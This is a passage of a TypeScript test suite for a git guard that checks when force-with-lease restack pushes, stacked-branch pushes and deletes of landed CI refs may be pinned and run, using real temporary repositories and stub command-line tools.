// Shep's guard asks (docs/plans/shep-free-guard.md): which command is one operation the
// guard can hand off, and what it pins. Real git in a temp HOME; entire is a stand-in.
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { afterEach, beforeEach, expect, test, vi } from "vite-plus/test";
import { busyOnce } from "./bd_busy.ts";
import guard, {
  argvText,
  changedFacts,
  decideBash,
  guardDefault,
  guardOperation,
  landSweep,
  markStart,
  opTarget,
  opWhat,
  pinOperation,
  readOut,
  runOf,
  Unchecked,
  withoutCard,
  type GuardFacts,
  type Read,
} from "../bstack/pi/extensions/guard.ts";

let dir: string;
let repo: string;
let origin: string;
const git = (...args: string[]) => execFileSync("git", ["-C", repo, ...args], { encoding: "utf8" }).trim();
const op = (command: string, cwd = "/nowhere") => {
  const got = guardOperation(command, cwd, dir);
  if (typeof got === "string") throw new Error(`${command}: ${got}`);
  return got;
};
const pin = (command: string, cwd?: string) => pinOperation(op(command, cwd));
// The trail entire trail show prints: changes with their state, repo, branch, head and base.
const trail = (changes: Record<string, unknown>[], extra: Record<string, unknown> = {}) =>
  writeFileSync(join(dir, "trail.json"), JSON.stringify({ id: "01TRAIL", number: 41, ...extra, changes }));
const change = (number: number, extra: Record<string, unknown> = {}) => ({
  repository: "app",
  repositoryId: "01REPO",
  number,
  status: "open",
  branch: "feature",
  base: "main",
  current: null,
  mergeability: { head_sha: git("rev-parse", "feature") },
  ...extra,
});
const publishBranches = () => git("push", "-q", "origin", "main", "feature");
// What entire trail stack --json prints: the server's answer, null when in no stack.
const stack = (value: unknown) => writeFileSync(join(dir, "stack.json"), JSON.stringify({ stack: value }));
// The entire calls whose words start so, as "<folder>|<words>".
const entireRan = (words: string) =>
  readFileSync(join(dir, "entire.argv"), "utf8")
    .trim()
    .split("\n")
    .filter((line) => line.split("|")[1].startsWith(words));

beforeEach(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), "guard-ask-")));
  for (const key of Object.keys(process.env)) if (/^(GIT_|BERCAIL_|HC_)/.test(key)) vi.stubEnv(key, undefined);
  vi.stubEnv("HOME", dir);
  vi.stubEnv("XDG_CONFIG_HOME", join(dir, "config"));
  vi.stubEnv("GIT_CONFIG_NOSYSTEM", "1");
  vi.stubEnv("GIT_AUTHOR_NAME", "Test");
  vi.stubEnv("GIT_COMMITTER_NAME", "Test");
  vi.stubEnv("GIT_AUTHOR_EMAIL", "test@example.invalid");
  vi.stubEnv("GIT_COMMITTER_EMAIL", "test@example.invalid");
  const bin = join(dir, "bin");
  mkdirSync(bin);
  writeFileSync(
    join(bin, "entire"),
    `#!/bin/sh\nprintf '%s|%s\\n' "$PWD" "$*" >> '${dir}/entire.argv'\n` +
      `[ "$2" = stack ] && exec cat '${dir}/stack.json'\n[ "$1" = repo ] && exec cat '${dir}/repo.json'\n` +
      `cat '${dir}/trail.json'\n`,
    { mode: 0o755 },
  );
  stack(null);
  writeFileSync(join(dir, "repo.json"), JSON.stringify({ repoId: "01REPO" }));
  vi.stubEnv("ENTIRE_BIN", join(bin, "entire"));
  writeFileSync(
    join(bin, "bd"),
    // As bd resolves its store: BEADS_DIR, else the folder's own .beads.
    `#!/bin/sh\nprintf '%s|%s\\n' "$PWD" "$*" >> '${dir}/bd.argv'\n` +
      `[ "$1" = context ] && { printf '{"beads_dir":"%s"}\\n' "\${BEADS_DIR:-$PWD/.beads}"; exit; }\n` +
      `cat '${dir}/comments.json'\n`,
    { mode: 0o755 },
  );
  vi.stubEnv("HANDOFF_BD_BIN", join(bin, "bd"));
  repo = join(dir, "repo");
  origin = join(dir, "origin.git");
  execFileSync("git", ["init", "-q", "-b", "main", repo]);
  execFileSync("git", ["init", "-q", "--bare", origin]);
  git("commit", "-q", "--allow-empty", "-m", "one");
  git("branch", "feature");
  git("remote", "add", "origin", origin);
});
afterEach(() => {
  vi.unstubAllEnvs();
  rmSync(dir, { recursive: true, force: true });
});

test("a push pins its checkout, the remote's URL and each commit to its full branch", async () => {
  const head = git("rev-parse", "HEAD");
  const facts = {
    kind: "push",
    dir: repo,
    gitDir: join(repo, ".git"),
    url: origin,
    refspecs: [`${head}:refs/heads/feature`],
  };
  expect(await pin(`git -C ${repo} push origin feature`)).toStrictEqual(facts);
  // The folder a cd names, a relative -C, and each way a refspec names its branch.
  expect(await pin(`cd ${repo} && git push origin feature`)).toStrictEqual(facts);
  expect(await pin("git -C repo push origin feature", dir)).toStrictEqual(facts);
  expect(
    await pin(`git -C ${repo} push origin HEAD feature:refs/heads/other ${head}^{commit}:refs/heads/third`),
  ).toMatchObject({
    refspecs: [`${head}:refs/heads/main`, `${head}:refs/heads/other`, `${head}:refs/heads/third`],
  });
});

// A restack a desk prepared (bercail-i5dx): origin has feature at the old head, and the
// handoff that started the desk names the checkout on feature, which it rewrote.
const handoff = (fields: Record<string, unknown> = {}) =>
  JSON.stringify({
    at: "2026-11-24T10:00:00Z",
    ok: true,
    agent_started: true,
    desk: "t1",
    path: repo,
    repo,
    branch: "feature",
    ...fields,
  });
const journal = (name: string, ...lines: string[]) =>
  writeFileSync(join(dir, "state/bercail", name), lines.map((line) => `${line}\n`).join(""));
const restack = () => {
  git("push", "-q", "origin", "main", "feature");
  execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/main"]);
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  mkdirSync(join(dir, "state/bercail"), { recursive: true });
  journal("handoffs.jsonl", handoff());
  const old = git("rev-parse", "feature");
  git("checkout", "-q", "feature");
  git("commit", "-q", "--amend", "--allow-empty", "-m", "restacked");
  return { old, head: git("rev-parse", "HEAD") };
};
const leasePush = (old: string, head: string, branch = "feature") =>
  `git -C ${repo} push --force-with-lease=refs/heads/${branch}:${old} origin ${head}:refs/heads/${branch}`;

test("a restack's lease push pins both heads to the desk's own branch, runs leased, and never defaults", async () => {
  const { old, head } = restack();
  const lease = { ref: "refs/heads/feature", old };
  const facts = await pin(leasePush(old, head));
  expect(facts).toStrictEqual({
    kind: "push",
    dir: repo,
    gitDir: join(repo, ".git"),
    url: origin,
    refspecs: [`${head}:refs/heads/feature`],
    lease,
    handoff: expect.stringMatching(/^[0-9a-f]{64}$/),
  });
  const { argv } = runOf(facts);
  expect(argv).toStrictEqual([
    "git",
    "-C",
    repo,
    "push",
    "--no-follow-tags",
    "--recurse-submodules=no",
    `--force-with-lease=refs/heads/feature:${old}`,
    origin,
    `${head}^{commit}:refs/heads/feature`,
  ]);
  expect(opWhat(facts)).toBe(`force-with-lease push of ${origin} refs/heads/feature`);
  const reversible = async (command: string) =>
    command.endsWith("bercail") ? JSON.stringify({ policy: { merge_reversible: true } }) : origin;
  expect(await guardDefault(facts, reversible)).toStrictEqual({
    defaults: false,
    why: "a force-with-lease push replaces the branch's history on the remote",
  });
  // Someone pushes after the last check: git's lease refuses, and their head stays.
  const theirs = git("commit-tree", "-m", "theirs", `${old}^{tree}`);
  git("push", "-q", "origin", `${theirs}:refs/heads/feature`, "--force");
  expect(() => execFileSync(argv[0], argv.slice(1), { stdio: "pipe" })).toThrow(/stale info/);
  expect(execFileSync("git", ["-C", origin, "rev-parse", "feature"], { encoding: "utf8" }).trim()).toBe(theirs);
});

test.each([
  ["a lease on another branch", (old: string, head: string) => leasePush(old, head).replace(/feature$/, "x")],
  ["a short old head", (old: string, head: string) => leasePush(old.slice(0, 12), head)],
  ["a short ref in the lease", (old: string, head: string) => leasePush(old, head).replace("=refs/heads/", "=")],
  ["a new head by name", (old: string) => leasePush(old, "HEAD")],
  ["two refspecs", (old: string, head: string) => `${leasePush(old, head)} ${head}:refs/heads/y`],
  [
    "the lease after the remote",
    (old: string, head: string) => leasePush(old, head).replace(/(--force\S+) origin/, "origin $1"),
  ],
  ["no -C", (old: string, head: string) => leasePush(old, head).replace(`-C ${repo} `, "")],
  ["a relative -C", (old: string, head: string) => leasePush(old, head).replace(`-C ${repo}`, "-C repo")],
  ["a cd", (old: string, head: string) => `cd ${dir} && ${leasePush(old, head)}`],
] as const)("a lease push with %s is no operation the guard hands off", (_name, command) => {
  const [old, head] = ["a".repeat(40), "b".repeat(40)];
  expect(guardOperation(command(old, head), dir, dir)).toMatch(/no flags|git -C <absolute path>/);
});

test.each([
  [
    "no desk's handoff",
    () => rmSync(join(dir, "state/bercail/handoffs.jsonl")),
    /no desk's handoff names .* on feature/,
  ],
  [
    "a handoff on another branch",
    () => journal("handoffs.jsonl", handoff({ branch: "other" })),
    /no desk's handoff names/,
  ],
  [
    "a handoff of another repo",
    () => journal("handoffs.jsonl", handoff({ repo: origin })),
    /names the repo .*, not this checkout's/,
  ],
  [
    "a handoff whose repo is gone",
    () => journal("handoffs.jsonl", handoff({ repo: join(dir, "gone") })),
    /names the repo/,
  ],
  [
    "only a spawn that never started a desk",
    () => journal("handoffs.jsonl", handoff({ ok: false, agent_started: false })),
    /no desk's handoff names/,
  ],
  [
    "a desk whose checkout cleanup retired",
    () => journal("retired.jsonl", JSON.stringify({ v: 1, at: "2026-11-24T11:00:00Z", path: repo })),
    /bercail cleanup retired .* after its desk started/,
  ],
  [
    "a retirement in the second its desk started",
    () => journal("retired.jsonl", JSON.stringify({ v: 1, at: "2026-11-24T10:00:00Z", path: repo })),
    /bercail cleanup retired/,
  ],
  [
    "a later spawn that failed on another branch",
    () => journal("handoffs.jsonl", handoff(), handoff({ at: "2026-11-24T12:00:00Z", ok: false, branch: "other" })),
    null,
  ],
  [
    "a checkout reused by a new desk after a retirement",
    () => {
      journal("retired.jsonl", JSON.stringify({ v: 1, at: "2026-11-24T09:00:00Z", path: repo }));
      journal("handoffs.jsonl", handoff({ at: "2026-11-24T08:00:00Z", branch: "old" }), handoff());
    },
    null,
  ],
  ["a checkout on another branch", () => git("checkout", "-q", "main"), /is not on feature/],
  [
    "a desk that committed since",
    () => git("commit", "-q", "--allow-empty", "-m", "three"),
    /feature is at [0-9a-f]{40} in .*, not/,
  ],
  [
    "a remote whose default branch it is",
    () => execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/feature"]),
    /feature is the default branch of /,
  ],
  [
    "a remote whose default branch it cannot read",
    () => execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/unborn"]),
    /cannot read the default branch of /,
  ],
  [
    "a remote someone pushed to since",
    () =>
      git("push", "-q", "--force", "origin", `${git("commit-tree", "-m", "theirs", "HEAD^{tree}")}:refs/heads/feature`),
    /feature is at [0-9a-f]{40} on .*, not the old head/,
  ],
])("a lease push with %s: pins only where no reason is named", async (_name, change, why) => {
  const { old, head } = restack();
  change();
  if (why) await expect(pin(leasePush(old, head))).rejects.toThrow(why);
  else await expect(pin(leasePush(old, head))).resolves.toMatchObject({ lease: { old } });
});

test("a desk's linked worktree pins its lease push: the handoff names the main checkout as its repo", async () => {
  restack();
  const worktree = join(dir, "repo.topic");
  git("worktree", "add", "-q", "-b", "topic", worktree, "main");
  git("push", "-q", "origin", "topic");
  const old = git("rev-parse", "topic");
  execFileSync("git", ["-C", worktree, "commit", "-q", "--amend", "--allow-empty", "-m", "restacked"]);
  const head = execFileSync("git", ["-C", worktree, "rev-parse", "HEAD"], { encoding: "utf8" }).trim();
  journal("handoffs.jsonl", handoff({ path: worktree, repo, branch: "topic" }));
  const command = `git -C ${worktree} push --force-with-lease=refs/heads/topic:${old} origin ${head}:refs/heads/topic`;
  expect(await pin(command)).toMatchObject({ dir: worktree, lease: { ref: "refs/heads/topic", old } });
  journal("handoffs.jsonl", handoff({ path: worktree, repo: worktree, branch: "topic" }));
  await expect(pin(command)).rejects.toThrow(/names the repo .*repo\.topic, not this checkout's .*repo$/);
});

// A desk's restacked stack (bercail-n0jv): main → base → mid → top, the desk's handoff on mid
// in a linked worktree. other is another stack on the same trunk; stray grows from mid's old
// head but no stack lists it. The desk rewrote all five and, as gt does, left its checkout on
// top. Origin has each at its old head. The stack is in gh stack's catalog or Graphite's
// store, both in the repo's shared git dir.
const stackShapes = {
  "gh stack's catalog": { git: "gh", write: (common: string) => ghStack(common) },
  "Graphite's store with a trunk": { git: "gt", write: (common: string) => graphite(common, { trunk: "main" }) },
  "Graphite's store with trunks": {
    git: "gt",
    write: (common: string) => graphite(common, { trunks: [{ name: "main" }] }),
  },
};
const ghStack = (common: string, layers = ["base", "mid", "top"]) =>
  writeFileSync(
    join(common, "gh-stack"),
    JSON.stringify({
      schemaVersion: 1,
      repository: "github.com/acme/app",
      stacks: [
        {
          trunk: { branch: "main" },
          branches: layers.map((branch, i) => ({ branch, pullRequest: { number: i + 1 } })),
        },
        { trunk: { branch: "main" }, branches: [{ branch: "other", pullRequest: { number: 4 } }] },
      ],
    }),
  );
const graphite = (common: string, config: Record<string, unknown>) => {
  writeFileSync(join(common, ".graphite_repo_config"), JSON.stringify(config));
  const rows = "('main', null), ('base', 'main'), ('mid', 'base'), ('top', 'mid'), ('other', 'main')";
  const db = new DatabaseSync(join(common, ".graphite_metadata.db"));
  db.exec(
    `create table branch_metadata (branch_name text primary key, parent_branch_name text); insert into branch_metadata values ${rows};`,
  );
  db.close();
};
const stacked = (shape?: { git: string; write: (common: string) => void }) => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  mkdirSync(join(dir, "state/bercail"), { recursive: true });
  const worktree = join(dir, "repo.mid");
  const at = (...args: string[]) => execFileSync("git", ["-C", worktree, ...args], { encoding: "utf8" }).trim();
  const grow = (name: string, parent: string) => git("commit-tree", "-p", parent, "-m", name, "HEAD^{tree}");
  const parents = { base: "main", mid: "base", top: "mid", other: "main", stray: "mid" } as const;
  const branches = Object.keys(parents) as (keyof typeof parents)[];
  const old = {} as Record<keyof typeof parents, string>;
  for (const branch of branches) git("branch", branch, (old[branch] = grow(branch, parents[branch])));
  git("push", "-q", "origin", "main", ...branches);
  execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/main"]);
  git("worktree", "add", "-q", worktree, "mid");
  journal("handoffs.jsonl", handoff({ path: worktree, repo, branch: "mid", ...(shape ? { git: shape.git } : {}) }));
  shape?.write(join(repo, ".git"));
  // The restack: each branch over its parent's new head, the checkout left on top.
  at("switch", "-q", "top");
  const head = {} as Record<keyof typeof parents, string>;
  for (const branch of branches) {
    const parent = parents[branch];
    head[branch] = grow(`${branch} restacked`, parent === "main" ? "main" : head[parent]);
    if (branch !== "top") git("branch", "-f", branch, head[branch]);
  }
  at("reset", "-q", "--hard", head.top);
  const push = (branch: keyof typeof parents, to = head[branch]) =>
    `git -C ${worktree} push --force-with-lease=refs/heads/${branch}:${old[branch]} origin ${to}:refs/heads/${branch}`;
  return { worktree, old, head, push, at };
};

test.each(Object.entries(stackShapes))(
  "a restack of a desk's stack in %s pins each branch of it to both heads, whatever branch its checkout is on",
  async (_name, shape) => {
    const { worktree, old, head, push, at } = stacked(shape);
    expect(at("symbolic-ref", "HEAD")).toBe("refs/heads/top");
    const gitDir = realpathSync(join(repo, ".git/worktrees/repo.mid"));
    // Its handoff's branch, the parent under it, and the child above it.
    for (const branch of ["mid", "base", "top"] as const) {
      const lease = { ref: `refs/heads/${branch}`, old: old[branch] };
      const refspecs = [`${head[branch]}:refs/heads/${branch}`];
      const facts = await pin(push(branch));
      expect(facts, branch).toStrictEqual({
        kind: "push",
        dir: worktree,
        gitDir,
        url: origin,
        refspecs,
        lease,
        handoff: expect.stringMatching(/^[0-9a-f]{64}$/),
      });
      expect(runOf(facts).argv.slice(-3), branch).toStrictEqual([
        `--force-with-lease=refs/heads/${branch}:${old[branch]}`,
        origin,
        `${head[branch]}^{commit}:refs/heads/${branch}`,
      ]);
    }
    // Another stack on the same trunk, and a branch off the stack that no stack lists.
    await expect(pin(push("other"))).rejects.toThrow(/no desk's/);
    await expect(pin(push("stray"))).rejects.toThrow(/no desk's/);
    // A stack branch's new head is the one this checkout's repo has on it.
    await expect(pin(push("base", head.top))).rejects.toThrow(/base is at [0-9a-f]{40} in .*, not [0-9a-f]{40}/);
    // Only the backend the desk's handoff records: the same stack under the other is not its stack.
    journal("handoffs.jsonl", handoff({ path: worktree, repo, branch: "mid", git: shape.git === "gh" ? "gt" : "gh" }));
    await expect(pin(push("top"))).rejects.toThrow(/no desk's/);
    await expect(pin(push("base"))).rejects.toThrow(/no desk's/);
  },
);

test("a stack branch another live checkout has out or was handed is not the desk's to publish; a gone checkout's handoff is no veto, and a detached HEAD still pins", async () => {
  const shape = stackShapes["gh stack's catalog"];
  const { worktree, old, push, at } = stacked(shape);
  const desk = handoff({ path: worktree, repo, branch: "mid", git: shape.git });
  const other = join(dir, "repo.base");
  git("worktree", "add", "-q", other, "base");
  await expect(pin(push("base"))).rejects.toThrow(/base is checked out in .*repo\.base, so it is that checkout's/);
  // Its desk left base for another branch: its handoff still names base.
  execFileSync("git", ["-C", other, "switch", "-q", "--detach"]);
  const theirs = handoff({ at: "2026-11-24T09:00:00Z", desk: "t2", path: other, repo, branch: "base" });
  journal("handoffs.jsonl", theirs, desk);
  await expect(pin(push("base"))).rejects.toThrow(/the handoff of .*repo\.base names base, so it is that desk's/);
  // Retired, or gone from disk: its old handoff holds nothing.
  journal("retired.jsonl", JSON.stringify({ v: 1, at: "2026-11-24T09:30:00Z", path: other }));
  expect(await pin(push("base"))).toMatchObject({ lease: { ref: "refs/heads/base", old: old.base } });
  rmSync(join(dir, "state/bercail/retired.jsonl"));
  rmSync(other, { recursive: true, force: true });
  expect(await pin(push("base"))).toMatchObject({ lease: { ref: "refs/heads/base", old: old.base } });
  // The desk's own checkout detached, as mid-rebase: each stack branch is read from its ref.
  at("switch", "-q", "--detach");
  expect(await pin(push("top"))).toMatchObject({ lease: { ref: "refs/heads/top", old: old.top } });
  expect(await pin(push("mid"))).toMatchObject({ lease: { ref: "refs/heads/mid", old: old.mid } });
});

// The desk rebuilt its stack without mid, its handoff's branch (bercail-ydvg): base → top.
const dropMid = {
  gh: (common: string) => ghStack(common, ["base", "top"]),
  gt: (common: string) => {
    const db = new DatabaseSync(join(common, ".graphite_metadata.db"));
    db.exec(
      "delete from branch_metadata where branch_name = 'mid'; update branch_metadata set parent_branch_name = 'base' where branch_name = 'top';",
    );
    db.close();
  },
};

test.each(Object.entries(stackShapes))(
  "a stack rebuilt in %s without the handoff's branch pins each layer of the stack its checkout is on",
  async (_name, shape) => {
    const { old, push, at } = stacked(shape);
    dropMid[shape.git as keyof typeof dropMid](join(repo, ".git"));
    for (const branch of ["base", "top"] as const)
      expect(await pin(push(branch)), branch).toMatchObject({
        lease: { ref: `refs/heads/${branch}`, old: old[branch] },
      });
    await expect(pin(push("other"))).rejects.toThrow(/no desk's/);
    // Off the stack, only the handoff's dropped branch could vouch, and it no longer does.
    at("switch", "-q", "--detach");
    await expect(pin(push("base"))).rejects.toThrow(/no desk's/);
  },
);

test("stack metadata the guard cannot read refuses a stack branch rather than let the checkout's branch vouch", async () => {
  const { push } = stacked(stackShapes["gh stack's catalog"]);
  const catalog = join(repo, ".git/gh-stack");
  renameSync(catalog, `${catalog}.real`);
  symlinkSync(`${catalog}.real`, catalog);
  await expect(pin(push("top"))).rejects.toThrow(/the guard cannot read the stack of .*repo\.mid/);
  rmSync(catalog);
  writeFileSync(catalog, "{}");
  await expect(pin(push("top"))).rejects.toThrow(/gh-stack is not stack metadata the guard can read/);
});

test("a cycle in the handoff branch's Graphite parents refuses rather than let the checkout's branch vouch", async () => {
  const { push, at } = stacked(stackShapes["Graphite's store with a trunk"]);
  const db = new DatabaseSync(join(repo, ".git/.graphite_metadata.db"));
  db.exec("update branch_metadata set parent_branch_name = 'top' where branch_name = 'mid';");
  db.close();
  at("switch", "-q", "other");
  await expect(pin(push("other"))).rejects.toThrow(/graphite_metadata\.db is not stack metadata the guard can read/);
});

test("while the handoff's branch is in a stack, the checkout's branch vouches for no other stack", async () => {
  const { push, at } = stacked(stackShapes["gh stack's catalog"]);
  at("switch", "-q", "other");
  await expect(pin(push("other"))).rejects.toThrow(/no desk's/);
});

test("a stack branch gone from the desk's repo is refused, even beside a tag git would take for its name", async () => {
  const { head, push } = stacked(stackShapes["gh stack's catalog"]);
  git("branch", "-D", "base");
  git("tag", "refs/heads/base", head.base);
  expect(git("rev-parse", "--verify", "refs/heads/base")).toBe(head.base);
  await expect(pin(push("base"))).rejects.toThrow(/base is at no commit in .*repo\.mid, not [0-9a-f]{40}/);
});

test("a desk's own branch with its checkout elsewhere and no stack metadata is refused as off its branch", async () => {
  const { push } = stacked();
  await expect(pin(push("mid"))).rejects.toThrow(
    /repo\.mid is not on mid: a restack's push publishes the checkout's own branch/,
  );
});

test("a new desk's handoff stales the previous desk's stack card even with the same refs", async () => {
  const { worktree, push } = stacked(stackShapes["gh stack's catalog"]);
  const was = await pin(push("base"));
  journal("handoffs.jsonl", handoff({ path: worktree, branch: "mid", git: "gh", desk: "t2" }));
  expect(changedFacts(was, await pin(push("base")))).toEqual(["handoff changed"]);
});

test("with no stack metadata, a restack's lease push of a branch beside the desk's own does not pin", async () => {
  const { push } = stacked();
  await expect(pin(push("base"))).rejects.toThrow(/no desk's/);
  await expect(pin(push("top"))).rejects.toThrow(/no desk's/);
});

test("a desk's repo is read whole when its main checkout's path holds a newline", async () => {
  restack();
  const main = join(dir, "x\ny");
  const run = (cwd: string, ...args: string[]) =>
    execFileSync("git", ["-C", cwd, ...args], { encoding: "utf8" }).trim();
  execFileSync("git", ["init", "-q", "-b", "main", main]);
  execFileSync("git", ["init", "-q", join(dir, "x")]);
  run(main, "commit", "-q", "--allow-empty", "-m", "one");
  run(main, "remote", "add", "origin", origin);
  run(main, "push", "-q", "origin", "main:refs/heads/side");
  const worktree = join(dir, "side");
  run(main, "worktree", "add", "-q", "-b", "side", worktree);
  const old = run(worktree, "rev-parse", "HEAD");
  run(worktree, "commit", "-q", "--amend", "--allow-empty", "-m", "restacked");
  const head = run(worktree, "rev-parse", "HEAD");
  const command = `git -C ${worktree} push --force-with-lease=refs/heads/side:${old} origin ${head}:refs/heads/side`;
  journal("handoffs.jsonl", handoff({ path: worktree, repo: main, branch: "side" }));
  expect(await pin(command)).toMatchObject({ dir: worktree, lease: { old } });
  // The path's first line is another repo: not this checkout's.
  journal("handoffs.jsonl", handoff({ path: worktree, repo: join(dir, "x"), branch: "side" }));
  await expect(pin(command)).rejects.toThrow(/names the repo/);
});

test("a lease push of main, over a null old head, of a tag's hash, or from a subfolder does not pin", async () => {
  const { old, head } = restack();
  await expect(pin(leasePush("0".repeat(40), head))).rejects.toThrow(/on .*, not the old head 0{40}/);
  git("branch", "-f", "main", head);
  git("checkout", "-q", "main");
  await expect(pin(leasePush(old, head, "main"))).rejects.toThrow(/force push to main or master is blocked/);
  git("checkout", "-q", "feature");
  git("tag", "-a", "-m", "t", "t1");
  await expect(pin(leasePush(old, git("rev-parse", "t1")))).rejects.toThrow(/is not a commit's full hash/);
  mkdirSync(join(repo, "sub"));
  await expect(pin(leasePush(old, head).replace(`-C ${repo}`, `-C ${repo}/sub`))).rejects.toThrow(
    /sub is not the worktree's top folder/,
  );
});

// A landed CI ref (bercail-zhus): origin's main and its bercail-land ref both hold the landed commit.
const landed = () => {
  git("commit", "-q", "--allow-empty", "-m", "landed");
  const sha = git("rev-parse", "HEAD");
  const ref = `refs/heads/bercail-land/feature/${sha}`;
  git("push", "-q", "origin", "main", `${sha}:${ref}`);
  execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/main"]);
  return { sha, ref };
};
const landDelete = (ref: string, sha: string, at = repo) =>
  `git -C ${at} push --force-with-lease=${ref}:${sha} origin :${ref}`;
const onOrigin = (ref: string) =>
  execFileSync("git", ["-C", origin, "for-each-ref", "--format=%(objectname)", ref], { encoding: "utf8" }).trim();

test("a delete of a landed CI ref pins the ref at its commit on the trunk, runs leased, and deletes only it", async () => {
  const { sha, ref } = landed();
  const facts = await pin(landDelete(ref, sha));
  expect(facts).toStrictEqual({
    kind: "push",
    dir: repo,
    gitDir: join(repo, ".git"),
    url: origin,
    refspecs: [],
    deletes: [{ ref, old: sha }],
  });
  const { argv } = runOf(facts);
  expect(argv).toStrictEqual([
    "git",
    "-C",
    repo,
    "push",
    "--no-follow-tags",
    "--recurse-submodules=no",
    `--force-with-lease=${ref}:${sha}`,
    origin,
    `:${ref}`,
  ]);
  expect(opWhat(facts)).toBe(`delete of ${origin} ${ref}`);
  execFileSync(argv[0], argv.slice(1), { stdio: "pipe" });
  expect(onOrigin(ref)).toBe("");
  expect(onOrigin("refs/heads/main")).toBe(sha);
});

test("a lease push or a CI-ref delete whose ls-remote fails could not be checked, which is no reason it no longer pins", async () => {
  const offline: Read = (command, args, cwd, env) =>
    args.includes("ls-remote")
      ? Promise.reject(Object.assign(new Error("git -C dir ls-remote: fatal: unable to access"), { code: 128 }))
      : readOut(command, args, cwd, env);
  const { sha, ref } = landed();
  await expect(pinOperation(op(landDelete(ref, sha)), offline)).rejects.toThrow(Unchecked);
  const { old, head } = restack();
  await expect(pinOperation(op(leasePush(old, head)), offline)).rejects.toThrow(Unchecked);
  // A remote that answers and no longer holds the commit is still a pin failure.
  await expect(pinOperation(op(leasePush(head, head)))).rejects.not.toThrow(Unchecked);
});

test("a delete of two landed CI refs leases each on its own: one moved after the last check stays, the other goes", async () => {
  const { sha, ref } = landed();
  const other = `refs/heads/bercail-land/other/${sha}`;
  git("push", "-q", "origin", `${sha}:${other}`);
  const command = `git -C ${repo} push --force-with-lease=${ref}:${sha} --force-with-lease=${other}:${sha} origin :${ref} :${other}`;
  const facts = await pin(command);
  expect(facts).toMatchObject({
    deletes: [
      { ref, old: sha },
      { ref: other, old: sha },
    ],
  });
  // Someone moves one after the last check: git's lease refuses that one, and the push is not atomic.
  git("push", "-q", "--force", "origin", `${git("rev-parse", "HEAD~1")}:${other}`);
  const { argv } = runOf(facts);
  expect(() => execFileSync(argv[0], argv.slice(1), { stdio: "pipe" })).toThrow(/stale info/);
  expect(onOrigin(other)).toBe(git("rev-parse", "HEAD~1"));
  expect(onOrigin(ref)).toBe("");
});

test.each([
  [
    "a ref moved since",
    ({ ref }: { ref: string }) => git("push", "-q", "--force", "origin", `HEAD~1:${ref}`),
    /bercail-land\/feature\/\w+ is at [0-9a-f]{40} on .*, not [0-9a-f]{40}/,
  ],
  ["a ref already gone", ({ ref }: { ref: string }) => git("push", "-q", "origin", `:${ref}`), /is at nothing on/],
  [
    "a commit the trunk does not have",
    ({ sha }: { sha: string }) => git("push", "-q", "--force", "origin", `${sha}~1:refs/heads/main`),
    /is not on refs\/heads\/main of .*, so deleting the ref could lose it/,
  ],
  [
    "a replace ref that puts the commit under the trunk here",
    ({ sha }: { sha: string }) => {
      git("push", "-q", "--force", "origin", `${sha}~1:refs/heads/main`);
      git("replace", "--graft", `${sha}~1`, sha);
    },
    /is not on refs\/heads\/main of/,
  ],
  [
    "a grafts file that puts the commit under the trunk here",
    ({ sha }: { sha: string }) => {
      git("push", "-q", "--force", "origin", `${sha}~1:refs/heads/main`);
      writeFileSync(join(repo, ".git/info/grafts"), `${git("rev-parse", `${sha}~1`)} ${sha}\n`);
    },
    /is not on refs\/heads\/main of/,
  ],
  [
    "a trunk at a commit this checkout lacks",
    () => {
      const other = join(dir, "other");
      execFileSync("git", ["clone", "-q", origin, other]);
      execFileSync("git", ["-C", other, "commit", "-q", "--allow-empty", "-m", "theirs"]);
      execFileSync("git", ["-C", other, "push", "-q", "origin", "main"]);
    },
    /refs\/heads\/main is at [0-9a-f]{40} on .*, which .* does not have; fetch it first/,
  ],
  [
    "the ref as the remote's default branch",
    ({ ref }: { ref: string }) => execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", ref]),
    /is the default branch of/,
  ],
  [
    "a remote with no default branch",
    () => execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/unborn"]),
    /cannot read the default branch of/,
  ],
  [
    "a trunk that moved on to a commit the checkout has",
    () => {
      git("commit", "-q", "--allow-empty", "-m", "next");
      git("push", "-q", "origin", "main");
    },
    null,
  ],
])("a delete of a landed CI ref with %s: pins only where no reason is named", async (_name, change, why) => {
  const was = landed();
  change(was);
  if (why) await expect(pin(landDelete(was.ref, was.sha))).rejects.toThrow(why);
  else await expect(pin(landDelete(was.ref, was.sha))).resolves.toMatchObject({ deletes: [{ old: was.sha }] });
});

// A superseded land ref (bercail-e5ujx): the trunk moved on, then made a change of its own to
// the file the ref's commit wrote, as land does when it replays that commit on a newer trunk.
const superseded = (mine: string, theirs: string, under = false) => {
  if (under) git("commit", "-q", "--allow-empty", "-m", "under");
  writeFileSync(join(repo, "a"), mine);
  git("add", "a");
  git("commit", "-q", "-m", "landed");
  const sha = git("rev-parse", "HEAD");
  const ref = `refs/heads/bercail-land/feature/${sha}`;
  git("reset", "-q", "--hard", under ? "HEAD~2" : "HEAD~1");
  git("commit", "-q", "--allow-empty", "-m", "theirs");
  writeFileSync(join(repo, "a"), theirs);
  git("add", "a");
  git("commit", "-q", "-m", "replayed");
  git("push", "-q", "origin", "main", `${sha}:${ref}`);
  execFileSync("git", ["-C", origin, "symbolic-ref", "HEAD", "refs/heads/main"]);
  return { sha, ref };
};

test.each([
  ["the same change", "a\n", "a\n", false, null],
  [
    "the same line but for its whitespace",
    "a b\n",
    "ab\n",
    false,
    /, and no commit there makes the same change, so deleting the ref/,
  ],
  ["another change to that file", "a\n", "b\n", false, /, and no commit there makes the same change/],
  ["the same change over a commit the trunk lacks", "a\n", "a\n", true, /, and no commit there makes the same change/],
])(
